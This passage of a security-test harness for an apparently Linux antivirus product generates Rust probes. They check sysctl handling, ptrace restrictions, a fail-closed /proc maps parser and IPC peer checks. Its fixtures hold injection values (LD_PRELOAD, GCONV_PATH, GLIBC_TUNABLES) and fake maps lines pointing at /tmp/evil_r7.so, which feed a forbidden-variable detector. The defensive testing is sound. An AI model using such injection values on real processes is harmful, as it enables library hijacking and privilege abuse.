    captured_cmds: list[list[str]] = []
    orig_auth, orig_run, orig_payload = sd._authorization, sd.subprocess.run, sd.PAYLOAD
    with tempfile.TemporaryDirectory(prefix="l5r7_1e01_") as td:
        fp = Path(td) / "payload.bin"
        fp.write_bytes(b"")
        try:
            sd._authorization = lambda _g: ["/usr/bin/pkexec"]
            sd.PAYLOAD = fp
            def _fake_run(cmd: list[str], **_kw: Any) -> Any:
                captured_cmds.append(list(cmd))
                return SimpleNamespace(returncode=0, stdout="")
            sd.subprocess.run = _fake_run
            g_stub = SimpleNamespace(step=lambda *_a, **_k: None, log=lambda *_a, **_k: None, stream_output=False)
            sd.admin_core(g_stub, True, "autonomous", "enforce", False, quiet_shield_sysctl=True)
            sd.admin_core(g_stub, True, "autonomous", "enforce", False, quiet_shield_sysctl=False)
        finally:
            sd._authorization, sd.subprocess.run, sd.PAYLOAD = orig_auth, orig_run, orig_payload
    admin_ok = (len(captured_cmds) == 2) and ("--quiet-shield-sysctl" in captured_cmds[0]) and ("--quiet-shield-sysctl" not in captured_cmds[1])
    rc21_ok = cli_parses_ok and help_docs_ok and plan_ok and admin_ok

    with tempfile.TemporaryDirectory(prefix="l5r7_1e01_sys_") as td:
        d = Path(td)
        d.chmod(0o755)
        canon = sc.quiet_shield_sysctl_bytes()
        custom_b = b"# Site admin sysctl policy R7 - preserve verbatim\nkernel.yama.ptrace_scope = 0\n"
        stale_new = b"# Managed by HearthAV Quiet Shield\nkernel.yama.ptrace_scope = 2\n"
        stale_old = b"# HearthAV Quiet Shield (Phase 1)\nkernel.yama.ptrace_scope = 2\n"

        f_custom = d / "custom.conf"
        f_custom.write_bytes(custom_b)
        prev_c = sc.install_quiet_shield_sysctl(target=f_custom, apply=False)
        inst_pres = (f_custom.read_bytes() == custom_b) and (prev_c == custom_b)
        rem_pres = (sc.remove_quiet_shield_sysctl(target=f_custom) is False) and f_custom.is_file() and (f_custom.read_bytes() == custom_b)

        f_m1 = d / "m1.conf"
        f_m1.write_bytes(stale_new)
        sc.install_quiet_shield_sysctl(target=f_m1, apply=False)
        m1_ok = (f_m1.read_bytes() == canon) and sc.remove_quiet_shield_sysctl(target=f_m1) and (not f_m1.exists())

        f_m2 = d / "m2.conf"
        f_m2.write_bytes(stale_old)
        sc.install_quiet_shield_sysctl(target=f_m2, apply=False)
        m2_ok = (f_m2.read_bytes() == canon) and sc.remove_quiet_shield_sysctl(target=f_m2) and (not f_m2.exists())

        f_src = d / "s.conf"
        f_src.write_bytes(stale_new)
        f_sym = d / "sym.conf"
        os.symlink(f_src, f_sym)
        f_hl = d / "hl_a.conf"
        f_hl.write_bytes(stale_new)
        os.link(f_hl, d / "hl_b.conf")

        def _raises_v(fn: Any) -> bool:
            try:
                fn()
                return False
            except ValueError:
                return True

        sym_hl_ok = (
            _raises_v(lambda: sc.install_quiet_shield_sysctl(target=f_sym, apply=False))
            and (not sc.remove_quiet_shield_sysctl(target=f_sym))
            and _raises_v(lambda: sc.install_quiet_shield_sysctl(target=f_hl, apply=False))
            and (not sc.remove_quiet_shield_sysctl(target=f_hl))
        )

        install_sh = (REPO_ROOT / "install-hearthav.sh").read_text(encoding="utf-8")
        idx_ns = install_sh.index("WANT_SYSCTL -eq 0")
        ns_block = install_sh[idx_ns:idx_ns + 360]
        shell_has_guard = "grep -qE '^# (Managed by HearthAV Quiet Shield|HearthAV Quiet Shield \\(Phase 1\\))'" in ns_block
        f_sc = d / "sh_c.conf"
        f_sc.write_bytes(custom_b)
        f_sm = d / "sh_m.conf"
        f_sm.write_bytes(stale_new)
        bash_pred = (
            'if [[ -f "$1" && ! -L "$1" ]] && '
            'grep -qE \'^# (Managed by HearthAV Quiet Shield|HearthAV Quiet Shield \\(Phase 1\\))\' "$1" 2>/dev/null; '
            'then echo RM; else echo KEEP; fi'
        )
        r_c = subprocess.run(["/bin/bash", "-c", bash_pred, "_", str(f_sc)], capture_output=True, text=True, check=True).stdout.strip()
        r_m = subprocess.run(["/bin/bash", "-c", bash_pred, "_", str(f_sm)], capture_output=True, text=True, check=True).stdout.strip()
        sh_ok = shell_has_guard and (r_c == "KEEP") and (r_m == "RM")
        rc18_ok = inst_pres and rem_pres and m1_ok and m2_ok and sym_hl_ok and sh_ok

    def_1e01 = rc21_ok and rc18_ok
    out["L5R7-1E-01"] = {
        "defended": def_1e01,
        "passed": def_1e01,
        "rc21_ok": rc21_ok,
        "rc18_ok": rc18_ok,
        "root_cause_id": None if def_1e01 else ("RC-21" if not rc21_ok else "RC-18"),
        "evidence": (
            f"KVM RC-21 CLI (--no-sysctl --check rc={cli_chk.returncode}, --help={help_docs_ok}, "
            f"plan={plan_ok}, admin_core={admin_ok})={rc21_ok}; RC-18 custom sysctl preserved="
            f"{inst_pres}/{rem_pres}, managed/legacy={m1_ok}/{m2_ok}, sym/hl_rej={sym_hl_ok}, sh_guard={sh_ok}."
        ),
    }

    # --- 5. L5R7-1E-02 KVM half (Benign Twin): ptrace rc=0 + fresh Balanced + upgrade opt-out ---
    qs_text = (HEARTH_ROOT / "system/90-hearthav-quiet-shield.conf").read_text(encoding="utf-8")
    userns_safe = not bool(re.search(r"^\s*kernel\.unprivileged_userns_clone\s*=\s*0", qs_text, re.M))
    kvm_scope = Path("/proc/sys/kernel/yama/ptrace_scope").read_text(encoding="utf-8").strip()
    libc = ctypes.CDLL("libc.so.6", use_errno=True)
    libc.ptrace.argtypes = [ctypes.c_ulong, ctypes.c_int, ctypes.c_void_p, ctypes.c_void_p]
    libc.ptrace.restype = ctypes.c_long
    child = subprocess.Popen(["/usr/bin/sleep", "5"])
    rc_att = -1
    try:
        rc_att = int(libc.ptrace(16, child.pid, None, None))
        if rc_att == 0:
            os.waitpid(child.pid, 0)
            libc.ptrace(17, child.pid, None, None)
    finally:
        child.kill()
        child.wait(timeout=5)

    old_home = os.environ.get("HOME")
    try:
        with tempfile.TemporaryDirectory(prefix="l5r7_1e02_f_") as td_f:
            os.environ["HOME"] = td_f
            of = sp.Options(True, True, False, "off", "off")
            aq = SimpleNamespace(quiet_shield=True, scanner_only=False, no_autostart=False, no_unified=False, wall=None, gate=None, enhanced=None, inspector=None, auto_quarantine=None, pause_process=None, immune_heal=None, no_sysctl=False)
            sp.apply_quiet_shield_args(of, aq, available=True, wall_options_fn=lambda: (("autonomous", "shadow", "off"), None), gate_eligible_fn=lambda: True, installed=False)
            pf = sd.protection_plan(of, aq)
            fresh_ok = (pf.enhanced is False) and (pf.immune_heal is True) and (of.wall == "autonomous") and (of.gate == "enforce") and (of.quiet_shield_sysctl is True)
        with tempfile.TemporaryDirectory(prefix="l5r7_1e02_u_") as td_u:
            os.environ["HOME"] = td_u
            su = Path(td_u) / ".local/state/hearthav-desktop"
            su.mkdir(parents=True, mode=0o700)
            sv = dict(ps.DEFAULTS)
            sv["immune_heal"] = False
            sv.update(prefs.ENHANCED)
            pfile = su / ps.NAME
            pfile.write_text(json.dumps(sv), encoding="utf-8")
            pfile.chmod(0o600)
            ou = sp.Options(True, True, False, "off", "off")
            sp.apply_quiet_shield_args(ou, aq, available=True, wall_options_fn=lambda: (("autonomous", "shadow", "off"), None), gate_eligible_fn=lambda: True, installed=True)
            pu = sd.protection_plan(ou, aq)
            upg_ok = (ou.wall == "off") and (ou.gate == "off") and (pu.immune_heal is False) and (pu.enhanced is True)
    finally:
        if old_home is not None:
            os.environ["HOME"] = old_home

    pass_1e02_kvm = (rc_att == 0) and userns_safe and fresh_ok and upg_ok
    out["L5R7-1E-02"] = {
        "defended": pass_1e02_kvm,
        "passed": pass_1e02_kvm,
        "root_cause_id": None if pass_1e02_kvm else "RC-10",
        "evidence": f"KVM RC-10 benign twin: ptrace(PTRACE_ATTACH) rc={rc_att} (yama.ptrace_scope={kvm_scope}), userns_safe={userns_safe}, fresh_balanced={fresh_ok}, upgrade_optouts_preserved={upg_ok}",
    }

    return out


# ---------------------------------------------------------------------------
# Modality 5: Ephemeral Offline Docker Rust Probes (/repo:ro, --network none)
# ---------------------------------------------------------------------------
def _build_defenses_r7_snippet(
    kvm_1a_maps: dict[str, Any],
    host_userns: dict[str, Any],
) -> str:
    rogue_space_line = json.dumps((kvm_1a_maps["rogue_space_lines"] or [""])[0] + "\n")
    rogue_cr_line = json.dumps((kvm_1a_maps["rogue_cr_lines"] or [""])[0] + "\n")
    kvm_plain_maps = json.dumps(kvm_1a_maps.get("kvm_plain_maps", ""))
    host_conf_bind_line = json.dumps((host_userns["conf_bind"]["rx_lines"] or [""])[0] + "\n")

    tpl = r'''
#[cfg(test)]
#[allow(clippy::indexing_slicing, clippy::unwrap_used, clippy::expect_used)]
mod l5r7_defenses_probes {
    use super::*;
    use std::ffi::CString;
    use std::os::unix::fs::{MetadataExt, PermissionsExt};

    #[test]
    fn l5r7_1a_defenses_full_matrix() {
        let uid = unsafe { libc::getuid() };
        let base_tmp = std::env::temp_dir().join(format!("l5r7_def_{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&base_tmp);
        let ddir = base_tmp.join(".local/share/hearthav-desktop");
        std::fs::create_dir_all(&ddir).unwrap();
        let dstr = ddir.to_str().unwrap();

        // --- 1. linux_makedev(major, minor) bit-for-bit parity vs libc::makedev across 8 unseen pairs ---
        let makedev_pairs: [(u32, u32); 8] = [
            (0x00, 0x01),
            (0xfc, 0x02),
            (0x101, 0x102),
            (0x2345, 0x6789),
            (0xffe, 0xfe),
            (0x2000, 0x300),
            (0xabcde, 0x54321),
            (0xffff_fffe, 0xffff_fffe),
        ];
        let mut makedev_matches = 0u32;
        for (maj, min) in makedev_pairs {
            let ours = linux_makedev(maj, min);
            let sys = libc::makedev(maj, min) as u64;
            if ours == sys {
                makedev_matches += 1;
            }
        }

        // --- 2. L5R7-1A-03 Benign Twin: live libc::dlopen of all 4 REAL 0o644 nlink=1 desktop libs
        //        + REAL VERBATIM unmodified Linux kernel /proc/<pid>/maps from real /usr/bin/python3 -I! ---
        let mut dl_handles: Vec<*mut libc::c_void> = Vec::new();
        for name in ["libhi_core.so", "libhs_lex_core.so", "libhs_confinement.so", "libhs_atlas.so"] {
            let src = format!("/repo/HearthAV/prebuilt/{name}");
            let dst = ddir.join(name);
            std::fs::copy(&src, &dst).unwrap();
            std::fs::set_permissions(&dst, std::fs::Permissions::from_mode(0o644)).unwrap();
            let cpath = CString::new(dst.to_str().unwrap()).unwrap();
            let h = unsafe { libc::dlopen(cpath.as_ptr(), libc::RTLD_NOW) };
            assert!(!h.is_null(), "dlopen failed for {name}");
            dl_handles.push(h);
        }
        let self_maps = std::fs::read_to_string("/proc/self/maps").unwrap();
        let mut live_4_lines = String::new();
        let mut matched_4 = 0usize;
        for line in self_maps.lines() {
            if line.contains(dstr) {
                live_4_lines.push_str(line);
                live_4_lines.push('\n');
                if line.split_whitespace().nth(1).is_some_and(|p| p.contains('x')) {
                    matched_4 += 1;
                }
            }
        }
        let real_desktop_maps = format!(
            "55a000000000-55a000010000 r-xp 00000000 08:01 10 /usr/bin/python3.12\n\
             7f0000100000-7f0000200000 r-xp 00000000 08:01 11 /usr/lib/x86_64-linux-gnu/libc.so.6\n\
             {live_4_lines}\
             7fff12340000-7fff12342000 r-xp 00000000 00:00 0 [vdso]\n\
             7fff12345000-7fff12346000 r-xp 00000000 00:00 0\n"
        );
        let live_4_accepted = matched_4 == 4
            && !maps_has_untrusted_exec_for(real_desktop_maps.as_bytes(), Some((dstr, uid, true)));

        // Spawn REAL `/usr/bin/python3 -I` in Docker to read verbatim unmodified kernel /proc/self/maps
        // (1) plain python3 -I + ctypes.CFUNCTYPE, and (2) python3 -I + ctypes.CFUNCTYPE + all 4 real desktop libs
        let py_plain_out = std::process::Command::new("/usr/bin/python3")
            .args([
                "-I", "-B", "-c",
                "import ctypes, pathlib; cb=ctypes.CFUNCTYPE(ctypes.c_int)(lambda: 7); assert cb()==7; print(pathlib.Path('/proc/self/maps').read_text(), end='')",
            ])
            .output()
            .expect("spawn plain python3");
        assert!(py_plain_out.status.success());
        let docker_plain_maps = py_plain_out.stdout;
        let docker_plain_str = String::from_utf8_lossy(&docker_plain_maps);
        let docker_plain_has_vmas = docker_plain_str.contains("[heap]")
            && docker_plain_str.contains("[stack]")
            && docker_plain_str.contains("[vvar]")
            && docker_plain_str.contains("[vdso]")
            && docker_plain_str.contains("[vsyscall]");
        let docker_verbatim_plain_accepted = !maps_has_untrusted_exec_for(&docker_plain_maps, None);

        let mut docker_plain_wrapped = b"\n   \n\t\n".to_vec();
        docker_plain_wrapped.extend_from_slice(&docker_plain_maps);
        docker_plain_wrapped.extend_from_slice(b"\n\t\n   \n");
        let docker_wrapped_plain_accepted = !maps_has_untrusted_exec_for(&docker_plain_wrapped, None);

        let py_4lib_code = format!(
            "import ctypes, pathlib; cb=ctypes.CFUNCTYPE(ctypes.c_int)(lambda: 9); assert cb()==9; \
             hs=[ctypes.CDLL('{dstr}/' + n) for n in ('libhi_core.so','libhs_lex_core.so','libhs_confinement.so','libhs_atlas.so')]; \
             print(pathlib.Path('/proc/self/maps').read_text(), end='')"
        );
        let py_4lib_out = std::process::Command::new("/usr/bin/python3")
            .args(["-I", "-B", "-c", &py_4lib_code])
            .output()
            .expect("spawn 4lib python3");
        assert!(py_4lib_out.status.success());
        let docker_4lib_maps = py_4lib_out.stdout;
        let docker_4lib_str = String::from_utf8_lossy(&docker_4lib_maps);
        let docker_4lib_all_present = docker_4lib_str.contains("libhi_core.so")
            && docker_4lib_str.contains("libhs_lex_core.so")
            && docker_4lib_str.contains("libhs_confinement.so")
            && docker_4lib_str.contains("libhs_atlas.so");
        let docker_verbatim_4lib_accepted = docker_4lib_all_present
            && !maps_has_untrusted_exec_for(&docker_4lib_maps, Some((dstr, uid, true)));

        let mut docker_4lib_wrapped = b"\n\n".to_vec();
        docker_4lib_wrapped.extend_from_slice(&docker_4lib_maps);
        docker_4lib_wrapped.extend_from_slice(b"\n   \n");
        let docker_wrapped_4lib_accepted =
            !maps_has_untrusted_exec_for(&docker_4lib_wrapped, Some((dstr, uid, true)));

        // Verbatim KVM Linux 6.8 plain /proc/self/maps fed directly into Docker Rust maps_has_untrusted_exec_for
        let kvm_plain_str: &str = __KVM_PLAIN_MAPS_JSON__;
        let kvm_verbatim_plain_accepted = !kvm_plain_str.is_empty()
            && !maps_has_untrusted_exec_for(kvm_plain_str.as_bytes(), None);

        let native_sys_maps = b"55b000000000-55b000080000 r-xp 00000000 08:01 501 /usr/bin/hearth-ctl\n\
            7f1000000000-7f1000180000 r-xp 00000000 08:01 502 /usr/lib/x86_64-linux-gnu/libc.so.6\n\
            7fff99990000-7fff99992000 r-xp 00000000 00:00 0 [vdso]\n\
            7f1000200000-7f1000201000 r-xp 00000000 00:00 0\n";
        let native_libffi_accepted = !maps_has_untrusted_exec_for(native_sys_maps, None);
        let docker_same_ns_self = same_user_namespace(std::process::id());

        // --- 3. L5R7-1A-01 Adversarial: RC-25 libhs_confinement.so bind-mount, dev/ino/nlink/space/CR ---
        let conf = ddir.join("libhs_confinement.so");
        let conf_meta = std::fs::symlink_metadata(&conf).unwrap();
        let good_ino = conf_meta.ino();
        let good_dev = conf_meta.dev();
        let good_maj = libc::major(good_dev);
        let good_min = libc::minor(good_dev);
        let conf_exact_line = format!(
            "7f000000-7f001000 r-xp 00002000 {:02x}:{:02x} {} {}\n",
            good_maj, good_min, good_ino, conf.display()
        );

        let host_conf_tpl: &str = __HOST_CONF_BIND_JSON__;
        let host_conf_map = host_conf_tpl.replace("__DESKTOP_DIR__", dstr);
        let rej_live_conf_bind = maps_has_untrusted_exec_for(host_conf_map.as_bytes(), Some((dstr, uid, true)));

        let mismatch_ino_line = format!(
            "7f000000-7f001000 r-xp 00002000 {:02x}:{:02x} {} {}\n",
            good_maj, good_min, good_ino.wrapping_add(88), conf.display()
        );
        let rej_mismatch_ino = maps_has_untrusted_exec_for(mismatch_ino_line.as_bytes(), Some((dstr, uid, true)));

        let diff_maj = good_maj.wrapping_add(1);
        let mismatch_dev_maj_line = format!(
            "7f000000-7f001000 r-xp 00002000 {:02x}:{:02x} {} {}\n",
            diff_maj, good_min, good_ino, conf.display()
        );
        let rej_mismatch_dev_maj = maps_has_untrusted_exec_for(mismatch_dev_maj_line.as_bytes(), Some((dstr, uid, true)));

        let diff_min = good_min.wrapping_add(1);
        let mismatch_dev_min_line = format!(
            "7f000000-7f001000 r-xp 00002000 {:02x}:{:02x} {} {}\n",
            good_maj, diff_min, good_ino, conf.display()
        );
        let rej_mismatch_dev_min = maps_has_untrusted_exec_for(mismatch_dev_min_line.as_bytes(), Some((dstr, uid, true)));

        let zero_ino_line = format!(
            "7f000000-7f001000 r-xp 00002000 {:02x}:{:02x} 0 {}\n",
            good_maj, good_min, conf.display()
        );
        let rej_zero_ino = maps_has_untrusted_exec_for(zero_ino_line.as_bytes(), Some((dstr, uid, true)));

        let hl_path = ddir.join("libhs_confinement_hardlink_r7.so");
        std::fs::hard_link(&conf, &hl_path).unwrap();
        let rej_hardlink = maps_has_untrusted_exec_for(conf_exact_line.as_bytes(), Some((dstr, uid, true)));
        std::fs::remove_file(&hl_path).unwrap();

        let rspace_tpl: &str = __ROGUE_SPACE_JSON__;
        let rcr_tpl: &str = __ROGUE_CR_JSON__;
        let rej_space = maps_has_untrusted_exec_for(
            rspace_tpl.replace("__DESKTOP_DIR__", dstr).as_bytes(),
            Some((dstr, uid, true)),
        );
        let rej_cr = maps_has_untrusted_exec_for(
            rcr_tpl.replace("__DESKTOP_DIR__", dstr).as_bytes(),
            Some((dstr, uid, true)),
        );

        // --- 4. L5R7-1A-01 Adversarial: Full 28-case RC-27 Fail-Closed Parser Matrix ---
        let valid_prefix = "7f000000-7f001000 r-xp 00000000 fc:01 100 /usr/lib/x86_64-linux-gnu/libc.so.6\n";
        let mut invalid_utf8_trailing = valid_prefix.as_bytes().to_vec();
        invalid_utf8_trailing.extend_from_slice(b"\xff\xfe\n");

        let rc27_cases: Vec<(&str, Vec<u8>, bool)> = vec![
            ("empty_bytes", b"".to_vec(), false),
            ("whitespace_only", b"   \n\t\n".to_vec(), false),
            ("crlf_tabs_only", b"\r\n  \t \r\n".to_vec(), false),
            ("invalid_utf8_standalone", b"\xff\xfe".to_vec(), false),
            ("invalid_utf8_trailing", invalid_utf8_trailing, false),
            ("trunc_1col", b"7f000000-7f001000\n".to_vec(), false),
            ("trunc_2col_rx", b"7f000000-7f001000 r-xp\n".to_vec(), false),
            ("trunc_2col_rw", format!("{valid_prefix}7f002000-7f003000 rw-p\n").into_bytes(), false),
            ("trunc_3col_rx", b"7f000000-7f001000 r-xp 00002000\n".to_vec(), false),
            ("trunc_4col_rx_nospace", b"7f000000-7f001000 r-xp 00002000 fc:01\n".to_vec(), false),
            ("trunc_4col_rx_trailspace", b"7f000000-7f001000 r-xp 00002000 fc:01   \n".to_vec(), false),
            ("trunc_4col_rw", format!("{valid_prefix}7f002000-7f003000 rw-p 00000000 fc:01\n").into_bytes(), false),
            ("dev_zz_01_rx_conf", format!("7f000000-7f001000 r-xp 00002000 zz:01 {good_ino} {}\n", conf.display()).into_bytes(), true),
            ("dev_zz_01_rx_tmp", b"7f000000-7f001000 r-xp 00002000 zz:01 12345 /tmp/evil_r7.so\n".to_vec(), false),
            ("dev_zz_01_rw", format!("{valid_prefix}7f002000-7f003000 rw-p 00000000 zz:01 0 [heap]\n").into_bytes(), false),
            ("dev_00_rx_conf", format!("7f000000-7f001000 r-xp 00002000 00 {good_ino} {}\n", conf.display()).into_bytes(), true),
            ("dev_00_rx_tmp", b"7f000000-7f001000 r-xp 00002000 00 12345 /tmp/evil_r7.so\n".to_vec(), false),
            ("dev_00_rw", format!("{valid_prefix}7f002000-7f003000 rw-p 00000000 00 0 [heap]\n").into_bytes(), false),
            ("dev_colon_01_rx", b"7f000000-7f001000 r-xp 00002000 :01 12345 /tmp/evil_r7.so\n".to_vec(), false),
            ("dev_colon_01_rw", format!("{valid_prefix}7f002000-7f003000 rw-p 00000000 :01 0 [heap]\n").into_bytes(), false),
            ("dev_fc_colon_rx", b"7f000000-7f001000 r-xp 00002000 fc: 12345 /tmp/evil_r7.so\n".to_vec(), false),
            ("dev_fc_colon_rw", format!("{valid_prefix}7f002000-7f003000 rw-p 00000000 fc: 0 [heap]\n").into_bytes(), false),
            ("dev_u32_overflow_rx", b"7f000000-7f001000 r-xp 00002000 100000000:01 12345 /tmp/evil_r7.so\n".to_vec(), false),
            ("ino_badino_rx", b"7f000000-7f001000 r-xp 00002000 fc:01 badino /tmp/evil_r7.so\n".to_vec(), false),
            ("ino_badino_rw", format!("{valid_prefix}7f002000-7f003000 rw-p 00000000 fc:01 badino [heap]\n").into_bytes(), false),
            ("ino_neg1_rx", b"7f000000-7f001000 r-xp 00002000 fc:01 -1 /tmp/evil_r7.so\n".to_vec(), false),
            ("ino_neg1_rw", format!("{valid_prefix}7f002000-7f003000 rw-p 00000000 fc:01 -1 [heap]\n").into_bytes(), false),
            ("ino_u64_overflow_rx", b"7f000000-7f001000 r-xp 00002000 fc:01 99999999999999999999999 /tmp/evil_r7.so\n".to_vec(), false),
        ];
        let mut rc27_rejected = 0usize;
        let mut rc27_failed: Vec<&str> = Vec::new();
        for (name, bytes, use_desk) in &rc27_cases {
            let rej = if *use_desk {
                maps_has_untrusted_exec_for(bytes, Some((dstr, uid, true)))
            } else {
                maps_has_untrusted_exec_for(bytes, None)
            };
            if rej {
                rc27_rejected += 1;
            } else {
                rc27_failed.push(name);
            }
        }
        let rc27_failed_json = rc27_failed.iter().map(|s| format!("\"{s}\"")).collect::<Vec<_>>().join(",");

        // --- 5. Regressions: RC-12 & RC-01 ---
        let p_env_over = base_tmp.join("env_over_r7");
        let mut e_over = b"PAD=".to_vec();
        e_over.resize(65700, b'D');
        e_over.push(0);
        e_over.extend_from_slice(b"LD_PRELOAD=/tmp/r7_ld.so\0");
        std::fs::write(&p_env_over, &e_over).unwrap();
        let env_over_none = read_proc_bounded(p_env_over.to_str().unwrap(), 65536).is_none();

        let env_vars_rej = env_has_forbidden_vars(b"HOME=/home/a\0GCONV_PATH=/tmp/r7_gc\0")
            && env_has_forbidden_vars(b"HOME=/home/a\0GLIBC_TUNABLES=glibc.malloc.mxfast=0\0")
            && env_has_forbidden_vars(b"HOME=/home/a\0HOSTALIASES=/tmp/r7_hosts\0")
            && env_has_forbidden_vars(b"HOME=/home/a\0GETCONF_DIR=/tmp/r7_gcdir\0")
            && env_has_forbidden_vars(b"HOME=/home/a\0LD_PRELOAD=/tmp/r7_ld.so\0");
        let tracer_rej = status_is_traced(b"Name:\tpython3\nTracerPid:\t5432\n")
            && status_is_traced(b"Name:\tpython3\nUid:\t1000\n")
            && !status_is_traced(b"Name:\tpython3\nTracerPid:\t0\n");

        let mk_chain = |tag: &str, sym_pos: &str| -> bool {
            let root = base_tmp.join(tag);
            std::fs::create_dir_all(&root).unwrap();
            let decoy = root.join("decoy_home");
            std::fs::create_dir_all(decoy.join(".local/share/hearthav-desktop")).unwrap();
            std::fs::write(decoy.join(".local/share/hearthav-desktop/.desktop-install"), b"1").unwrap();
            let home = root.join("home_u");
            if sym_pos == "home" {
                std::os::unix::fs::symlink(&decoy, &home).unwrap();
            } else {
                std::fs::create_dir_all(&home).unwrap();
                let local = home.join(".local");
                if sym_pos == ".local" {
                    std::os::unix::fs::symlink(decoy.join(".local"), &local).unwrap();
                } else {
                    std::fs::create_dir_all(&local).unwrap();
                    let share = local.join("share");
                    if sym_pos == "share" {
                        std::os::unix::fs::symlink(decoy.join(".local/share"), &share).unwrap();
                    } else {
                        std::fs::create_dir_all(&share).unwrap();
                        let hd = share.join("hearthav-desktop");
                        if sym_pos == "hearthav-desktop" {
                            std::os::unix::fs::symlink(decoy.join(".local/share/hearthav-desktop"), &hd).unwrap();
                        } else {
                            std::fs::create_dir_all(&hd).unwrap();
                            let mk = hd.join(".desktop-install");
                            if sym_pos == ".desktop-install" {
                                std::os::unix::fs::symlink(decoy.join(".local/share/hearthav-desktop/.desktop-install"), &mk).unwrap();
                            } else {
                                std::fs::write(&mk, b"1").unwrap();
                            }
                        }
                    }
                }
            }
            let hstr = home.to_str().unwrap();
            let script = format!("{hstr}/.local/share/hearthav-desktop/monitor.py");
            is_verified_desktop_user_entrypoint_under(hstr, &script, uid)
        };
        let sym_chain_ok = !mk_chain("r7_h", "home")
            && !mk_chain("r7_l", ".local")
            && !mk_chain("r7_s", "share")
            && !mk_chain("r7_d", "hearthav-desktop")
            && !mk_chain("r7_m", ".desktop-install")
            && mk_chain("r7_ok", "none");

        let rc01_ok = is_verified_alerts_exe("/usr/bin/python3", b"/usr/bin/python3\0-I\0/usr/lib/hearthav/hearthav\0monitor\0", 1000)
            && !is_verified_alerts_exe("/usr/bin/python3", b"/usr/bin/python3\0/usr/lib/hearthav/hearthav\0", 1000)
            && !is_verified_alerts_exe("/usr/bin/python3", b"/usr/bin/python3\0-I\0/home/alice/.local/share/hearthav-desktop/hearthav\0", 1000)
            && !is_verified_alerts_exe("/usr/bin/python3", b"/usr/bin/python3\0-I\0/usr/lib/hearthav/monitor.py\0\0\0", 1000);

        for h in dl_handles {
            unsafe { libc::dlclose(h); }
        }
        let _ = std::fs::remove_dir_all(&base_tmp);

        println!(
            "L5R7_RUST:L5R7-1A-01:{{\"makedev_matches\":{},\"rej_live_conf_bind\":{},\"rej_mismatch_ino\":{},\"rej_mismatch_dev_maj\":{},\"rej_mismatch_dev_min\":{},\"rej_zero_ino\":{},\"rej_hardlink\":{},\"rej_space\":{},\"rej_cr\":{},\"rc27_total\":{},\"rc27_rejected\":{},\"rc27_failed\":[{}],\"env_over_none\":{},\"env_vars_rej\":{},\"tracer_rej\":{},\"sym_chain_ok\":{},\"rc01_ok\":{}}}",
            makedev_matches, rej_live_conf_bind, rej_mismatch_ino, rej_mismatch_dev_maj, rej_mismatch_dev_min,
            rej_zero_ino, rej_hardlink, rej_space, rej_cr,
            rc27_cases.len(), rc27_rejected, rc27_failed_json,
            env_over_none, env_vars_rej, tracer_rej, sym_chain_ok, rc01_ok
        );
        println!(
            "L5R7_RUST:L5R7-1A-03:{{\"matched_4\":{},\"live_4_accepted\":{},\"docker_plain_has_vmas\":{},\"docker_verbatim_plain_accepted\":{},\"docker_wrapped_plain_accepted\":{},\"docker_verbatim_4lib_accepted\":{},\"docker_wrapped_4lib_accepted\":{},\"kvm_verbatim_plain_accepted\":{},\"native_libffi_accepted\":{},\"docker_same_ns_self\":{}}}",
            matched_4, live_4_accepted, docker_plain_has_vmas, docker_verbatim_plain_accepted,
            docker_wrapped_plain_accepted, docker_verbatim_4lib_accepted, docker_wrapped_4lib_accepted,
            kvm_verbatim_plain_accepted, native_libffi_accepted, docker_same_ns_self
        );
    }

    #[test]
    fn l5r7_1c_01_live_rust_listener_request_verified_vs_python_send_wall_cue() {
        use std::os::fd::AsRawFd;
        let uid = unsafe { libc::getuid() };
        let tmp = std::env::temp_dir().join(format!("l5r7_ipc_{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&tmp);
        std::fs::create_dir_all(&tmp).unwrap();
        std::fs::set_permissions(&tmp, std::fs::Permissions::from_mode(0o700)).unwrap();
        let sock_path = tmp.join("wall-cues");

        let mut listener = ipc::Listener::bind(&sock_path, 0o600).expect("bind real hearth_ipc::Listener");
        let py_code = format!(
            "import sys; from pathlib import Path; from types import SimpleNamespace; \
             sys.path.insert(0, '/repo/HearthAV/src/monitoring'); import hearth_mesh; \
             cue = SimpleNamespace(cue_kind='wall.mesh_egress_hold', target_pid=9207, lineage_token=0xCAFE77, target_ioc='', target_peer=0, ttl_seconds=60); \
             res = hearth_mesh.send_wall_cue_ipc(cue, sock_path=Path({:?}), verify_owner=False); \
             print('PY_SEND_RESULT:' + str(res))",
            sock_path.to_str().unwrap()
        );
        let child = std::process::Command::new("python3")
            .args(["-B", "-c", &py_code])
            .stdout(std::process::Stdio::piped())
            .stderr(std::process::Stdio::piped())
            .spawn()
            .expect("spawn python3 client");

        let mut rejected_by_rust = false;
        let deadline = std::time::Instant::now() + std::time::Duration::from_secs(3);
        while std::time::Instant::now() < deadline {
            let mut pfd = libc::pollfd {
                fd: listener.wait_fd().as_raw_fd(),
                events: libc::POLLIN,
                revents: 0,
            };
            let prc = unsafe { libc::poll(&mut pfd, 1, 50) };
            if prc > 0 {
                std::thread::sleep(std::time::Duration::from_millis(5));
                let accepted = listener
                    .request_verified(|| Some(uid), is_verified_alerts_peer)
                    .expect("request_verified");
                rejected_by_rust = accepted.is_none();
                break;
            }
        }

        let output = child.wait_with_output().expect("wait python3");
        let stdout = String::from_utf8_lossy(&output.stdout);
        let py_returned_true = stdout.contains("PY_SEND_RESULT:True");
        let py_returned_false = stdout.contains("PY_SEND_RESULT:False");
        let _ = std::fs::remove_dir_all(&tmp);
        println!(
            "L5R7_RUST:L5R7-1C-01-IPC:{{\"rejected_by_rust\":{},\"py_returned_false\":{},\"py_returned_true\":{}}}",
            rejected_by_rust, py_returned_false, py_returned_true
        );
    }
}
'''
    return (
        tpl.replace("__ROGUE_SPACE_JSON__", rogue_space_line)
        .replace("__ROGUE_CR_JSON__", rogue_cr_line)
        .replace("__KVM_PLAIN_MAPS_JSON__", kvm_plain_maps)
        .replace("__HOST_CONF_BIND_JSON__", host_conf_bind_line)
    )


def _build_hearthd_wall_r7_snippet(wire_frames: dict[str, str], num_peer_hash: int) -> str:
    tpl = r'''
#[cfg(test)]
#[allow(clippy::indexing_slicing, clippy::unwrap_used, clippy::expect_used)]
mod l5r7_hearthd_wall_probes {
    use super::*;
    use std::net::{IpAddr, Ipv4Addr};

    fn mk_ev(uid: u32, pid: u32, start: u64, kind: hearth_abi::Kind, class: hearth_abi::Class, ts: u64, dst: [u8; 4], port: u16) -> hearth_abi::Event {
